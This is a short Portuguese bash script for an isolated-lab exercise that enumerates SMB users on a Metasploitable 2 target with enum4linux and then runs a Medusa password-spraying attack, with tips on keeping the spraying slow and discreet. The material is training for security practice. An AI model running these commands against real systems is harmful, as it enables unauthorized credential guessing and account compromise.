#!/usr/bin/env bash
# =============================================================================
# Cenário 3 - Password spraying em SMB + enumeração de usuários
# Alvo: Metasploitable 2 (Samba na porta 445/139)
# Uso educacional em laboratório ISOLADO (rede host-only).
# =============================================================================
#
# Password spraying = em vez de testar MUITAS senhas em UM usuário (o que
# costuma travar a conta), testamos POUCAS senhas (geralmente 1) em MUITOS
# usuários. Isso reduz o risco de bloqueio e simula um ataque realista.

ALVO="192.168.56.102"
USUARIOS="../wordlists/usuarios.txt"
SENHAS_SPRAY="../wordlists/senhas-spraying.txt"

echo "=============================================="
echo "[ETAPA 1] Enumeração de usuários via SMB"
echo "=============================================="

# enum4linux faz enumeração completa (usuários, shares, políticas)
echo "[*] Rodando enum4linux (pode demorar um pouco)..."
enum4linux -U "${ALVO}" | tee ../docs/enum-smb.txt

# Alternativa moderna com netexec (sucessor do CrackMapExec):
# netexec smb "${ALVO}" --users
# nmap --script smb-enum-users -p445 "${ALVO}"

echo
echo "=============================================="
echo "[ETAPA 2] Password spraying com Medusa (SMB)"
echo "=============================================="

# Observe: usamos -P com poucas senhas (spraying). O módulo é smbnt.
medusa -h "${ALVO}" -U "${USUARIOS}" -P "${SENHAS_SPRAY}" -M smbnt -t 1 -v 4 \
  | tee ../docs/resultado-smb.txt

echo
echo "[*] Dica: -t 1 (uma thread) deixa o spraying mais lento e discreto."
echo "[*] Procure por 'ACCOUNT FOUND' no resultado acima."
